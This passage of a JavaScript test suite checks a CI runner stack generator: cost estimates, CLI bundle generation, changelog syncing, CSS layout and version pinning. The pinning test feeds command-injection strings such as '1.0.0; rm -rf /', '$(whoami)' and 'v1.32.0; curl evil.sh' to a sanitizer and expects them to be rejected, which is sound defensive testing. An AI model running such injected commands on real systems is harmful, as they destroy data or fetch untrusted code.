    infra: { deploymentTarget: 'azure-aks', tier: 'production', useSpot: true, privateNetwork: false, scaleToZero: false }
  });
  assert.ok(eksCost.low >= 73, 'EKS cost must include $73/mo control plane fee');
  assert.ok(aksCost.low > 0, 'AKS cost must be positive');
});

test('highlightCode supports json language without altering textContent', () => {
  const sample = JSON.stringify({ schemaVersion: '1.0.0', enabled: true, count: 3, tag: '<your-org>' }, null, 2);
  const html = highlightCode(sample, 'json');
  assert.match(html, /class="hl-key"/);
  assert.match(html, /class="hl-bool"/);
  assert.match(html, /class="hl-number"/);
  assert.match(html, /class="hl-placeholder"/);
});


test('parseStackSpec round-trips generated stack-spec.json across targets', () => {
  const input = {
    runner: 'gitlab-runner',
    imageSource: 'fok666',
    fok666Profile: 'iac-pwsh',
    fok666Registry: 'ghcr',
    platforms: ['linux/amd64', 'linux/arm64'],
    ephemeral: true,
    nonRoot: true,
    pinVersions: true,
    infra: {
      deploymentTarget: 'aws-eks',
      region: 'eu-west-1',
      projectName: 'ci-platform',
      scaleToZero: true,
      k8s: { namespace: 'runners-prod', containerMode: 'kubernetes', maxReplicas: 25 }
    }
  };
  const blueprint = generateStackBlueprint(input);
  const parsed = parseStackSpec(blueprint.json);
  assert.equal(parsed.runner, 'gitlab-runner');
  assert.equal(parsed.imageSource, 'fok666');
  assert.equal(parsed.fok666Profile, 'iac-pwsh');
  assert.equal(parsed.infra.deploymentTarget, 'aws-eks');
  assert.equal(parsed.infra.cloud, 'aws');
  assert.equal(parsed.infra.region, 'eu-west-1');
  assert.equal(parsed.infra.k8s.namespace, 'runners-prod');
  assert.equal(parsed.infra.k8s.maxReplicas, 25);

  assert.throws(() => parseStackSpec('{bad json'), /Invalid stack-spec JSON/);
  assert.throws(() => parseStackSpec({}), /runner\.platform/);
});

test('CLI init, validate, and generate produce a complete stack bundle', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'selfhosted-devops-cli-'));
  try {
    const cliPath = new URL('../../bin/selfhosted-devops.mjs', import.meta.url).pathname;
    const specPath = path.join(tmpDir, 'stack-spec.json');
    const outDir = path.join(tmpDir, 'out');

    execFileSync(process.execPath, [cliPath, 'init', '--runner', 'github-runner', '--target', 'aws-ec2', '--out', specPath]);
    assert.ok(fs.existsSync(specPath), 'init should write stack-spec.json');

    const validateOut = execFileSync(process.execPath, [cliPath, 'validate', '--spec', specPath, '--json'], { encoding: 'utf8' });
    const report = JSON.parse(validateOut);
    assert.ok(['pass', 'warning'].includes(report.status));

    execFileSync(process.execPath, [cliPath, 'generate', '--spec', specPath, '--out', outDir]);
    assert.ok(fs.existsSync(path.join(outDir, 'Dockerfile')));
    assert.ok(fs.existsSync(path.join(outDir, 'aws/ec2-single/terraform.tfvars')));
    assert.ok(fs.existsSync(path.join(outDir, 'stack-spec.json')));
    assert.ok(fs.existsSync(path.join(outDir, 'environment-architecture.svg')));

    const pkg = JSON.parse(fs.readFileSync(new URL('../../package.json', import.meta.url), 'utf8'));
    const cliVersion = execFileSync(process.execPath, [cliPath, '--version'], { encoding: 'utf8' }).trim();
    assert.equal(cliVersion, pkg.version);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('sync-release-metadata updates package.json and CHANGELOG.md idempotently', async () => {
  const { syncReleaseMetadata } = await import('../../scripts/sync-release-metadata.mjs');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'selfhosted-devops-rel-'));
  try {
    const pkgPath = path.join(tmpDir, 'package.json');
    const changelogPath = path.join(tmpDir, 'CHANGELOG.md');
    fs.writeFileSync(pkgPath, '{\n  "name": "selfhosted-devops",\n  "version": "1.14.1"\n}\n', 'utf8');
    fs.writeFileSync(
      changelogPath,
      '# Changelog\n\n## [Unreleased]\n\n## [1.14.1] - 2027-01-01\n\n### Fixed\n- Old fix.\n',
      'utf8'
    );

    const rawNotes = [
      '## [1.15.0](https://github.com/fok666/selfhosted-devops/compare/v1.14.1...v1.15.0) (2027-01-02)',
      '',
      '### 🚀 Features',
      '',
      '* **pages:** link verification findings (#146)'
    ].join('\n');

    const first = syncReleaseMetadata({
      version: 'v1.15.0',
      date: '2027-01-02',
      notes: rawNotes,
      packageJsonPath: pkgPath,
      changelogPath
    });
    assert.deepEqual(first, { version: '1.15.0', packageUpdated: true, changelogUpdated: true });
    assert.equal(JSON.parse(fs.readFileSync(pkgPath, 'utf8')).version, '1.15.0');
    const changelog = fs.readFileSync(changelogPath, 'utf8');
    assert.match(changelog, /^## \[Unreleased\]\n\n## \[1\.15\.0\] - 2027-01-02\n\n### 🚀 Features/m);
    assert.doesNotMatch(changelog, /compare\/v1\.14\.1\.\.\.v1\.15\.0/);

    const second = syncReleaseMetadata({
      version: '1.15.0',
      date: '2027-01-02',
      notes: rawNotes,
      packageJsonPath: pkgPath,
      changelogPath
    });
    assert.deepEqual(second, { version: '1.15.0', packageUpdated: false, changelogUpdated: false });
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('styles.css mobile media queries prevent squeezed code panels and horizontal overflow', () => {
  const cssPath = new URL('../styles.css', import.meta.url);
  const css = fs.readFileSync(cssPath, 'utf8');

  const mobile1024Idx = css.indexOf('@media (max-width: 1024px)');
  const mobile680Idx = css.indexOf('@media (max-width: 680px)');
  assert.ok(mobile1024Idx !== -1 && mobile680Idx > mobile1024Idx, 'Expected 1024px and 680px media queries');

  const block1024 = css.slice(mobile1024Idx, mobile680Idx);
  const block680 = css.slice(mobile680Idx);

  assert.match(block1024, /\.layout\s*\{[^}]*grid-template-columns:\s*minmax\(0,\s*1fr\)/, 'Mobile layout must use minmax(0, 1fr)');
  assert.match(block1024, /\.tab-panel,\s*\.tab-panel\.tab-panel-fill\.active\s*\{[^}]*flex:\s*none;/, 'Mobile fill tab-panel must reset flex: none');
  assert.match(block1024, /\.tab-panel,\s*\.tab-panel\.tab-panel-fill\.active\s*\{[^}]*min-height:\s*auto;/, 'Mobile fill tab-panel must reset min-height: auto');
  assert.match(block1024, /\.tab-panel,\s*\.tab-panel\.tab-panel-fill\.active\s*\{[^}]*overflow:\s*visible;/, 'Mobile fill tab-panel must reset overflow: visible on both axes');
  assert.match(block1024, /\.tab-panel\.tab-panel-fill\s*>\s*\.code-block\s*\{[^}]*min-height:\s*\d+px;/, 'Mobile fill code-block must have explicit min-height');
  assert.match(block680, /overflow-x:\s*clip;/, 'Small mobile viewport should clip stray horizontal overflow');
  assert.match(block680, /\.topbar\s*\{[^}]*position:\s*static;/, 'Small mobile topbar should unstick to preserve vertical space');
});

test('expanded version pinning supports 20+ components, custom overrides, sanitization, and stack-spec round-trip', () => {
  // Verify expanded catalog versionPin coverage
  const pinnableIds = Object.values(catalog.COMPONENTS)
    .filter((c) => Boolean(c.versionPin))
    .map((c) => c.id);
  assert.ok(pinnableIds.length >= 20, `Expected at least 20 pinnable components, got ${pinnableIds.length}`);
  for (const id of ['aws-cli', 'terraform', 'helm', 'kustomize', 'kubelogin', 'argocd', 'flux', 'powershell', 'jq-yq', 'trivy', 'tflint', 'golang']) {
    assert.ok(pinnableIds.includes(id), `Expected ${id} to support version pinning`);
  }

  // Verify sanitizeVersionPin accepts valid versions and rejects injection payloads
  assert.deepEqual(sanitizeVersionPin('v1.32.4'), { valid: true, value: 'v1.32.4' });
  assert.deepEqual(sanitizeVersionPin('2.24.0+build.1'), { valid: true, value: '2.24.0+build.1' });
  assert.deepEqual(sanitizeVersionPin('1.0.0; rm -rf /'), { valid: false, value: '' });
  assert.deepEqual(sanitizeVersionPin('$(whoami)'), { valid: false, value: '' });

  // Custom overrides flow into getActiveVersionPins, Dockerfile, and stack-spec.json
  const customCfg = {
    runner: 'github-runner',
    imageSource: 'custom',
    components: ['kubectl', 'helm', 'terraform', 'trivy', 'python'],
    pinVersions: true,
    versionOverrides: {
      GITHUB_RUNNER_VERSION: '2.323.0',
      KUBECTL_VERSION: 'v1.32.1',
      HELM_VERSION: 'v3.16.4',
      TERRAFORM_VERSION: '1.10.5'
    }
  };
  const active = getActiveVersionPins(customCfg);
  assert.equal(active.applicable, true);
  assert.equal(active.pins.length, 5); // runner + kubectl + helm + terraform + trivy
  assert.equal(active.unpinnedComponents.length, 1); // python
  assert.equal(active.unpinnedComponents[0].id, 'python');
  assert.equal(active.pins.find((p) => p.arg === 'KUBECTL_VERSION').value, 'v1.32.1');
  assert.equal(active.pins.find((p) => p.arg === 'KUBECTL_VERSION').isCustom, true);
  assert.equal(active.pins.find((p) => p.arg === 'TRIVY_VERSION').isCustom, false);

  const df = generateDockerfile(customCfg);
  assert.match(df, /^ARG GITHUB_RUNNER_VERSION=2\.323\.0$/m);
  assert.match(df, /^ARG KUBECTL_VERSION=v1\.32\.1$/m);
  assert.match(df, /^ARG HELM_VERSION=v3\.16\.4$/m);
  assert.match(df, /^ARG TERRAFORM_VERSION=1\.10\.5$/m);
  assert.match(df, /^ARG TRIVY_VERSION=/m);

  // Blueprint includes pinnedVersions and parseStackSpec round-trips custom overrides
  const bp = generateStackBlueprint(customCfg);
  assert.equal(bp.spec.image.pinnedVersions.KUBECTL_VERSION, 'v1.32.1');
  assert.equal(bp.spec.image.pinnedVersions.HELM_VERSION, 'v3.16.4');
  const roundTripped = parseStackSpec(bp.json);
  assert.equal(roundTripped.pinVersions, true);
  assert.equal(roundTripped.versionOverrides.KUBECTL_VERSION, 'v1.32.1');
  assert.equal(roundTripped.versionOverrides.HELM_VERSION, 'v3.16.4');

  // Prebuilt fok666 with no extra tools is not applicable for pinning
  const prebuiltPins = getActiveVersionPins({
    runner: 'github-runner',
    imageSource: 'fok666',
    fok666Profile: 'iac',
    components: catalog.PRESETS.iac.components,
    pinVersions: true
  });
  assert.equal(prebuiltPins.applicable, false);
  assert.equal(prebuiltPins.pins.length, 0);

  // Thin-extension fok666 pins only the extra layered components and triggers SEC-004 when unpinned
  const extCfg = {
    runner: 'github-runner',
    imageSource: 'fok666',
    fok666Profile: 'minimal',
    components: ['kubectl', 'trivy'],
    pinVersions: false
  };
  const extPins = getActiveVersionPins(extCfg);
  assert.equal(extPins.applicable, true);
  assert.deepEqual(extPins.pins.map((p) => p.arg), ['KUBECTL_VERSION', 'TRIVY_VERSION']);
  const extReport = validateConfig(extCfg);
  assert.ok(extReport.findings.some((f) => f.id === 'SEC-004'), 'Thin extension with unpinned tools should emit SEC-004');

  // Invalid custom version override emits INPUT-002 error
  const badPinReport = validateConfig({
    ...customCfg,
    versionOverrides: { KUBECTL_VERSION: 'v1.32.0; curl evil.sh' }
  });
  assert.ok(badPinReport.findings.some((f) => f.id === 'INPUT-002' && f.severity === 'error'));

  // index.html includes the expandable version pins editor panel
  const html = fs.readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  assert.match(html, /id="version-pins-panel"/);
  assert.match(html, /id="version-pins-grid"/);
  assert.match(html, /id="copy-build-args-btn"/);
  assert.match(html, /id="reset-version-pins-btn"/);
});
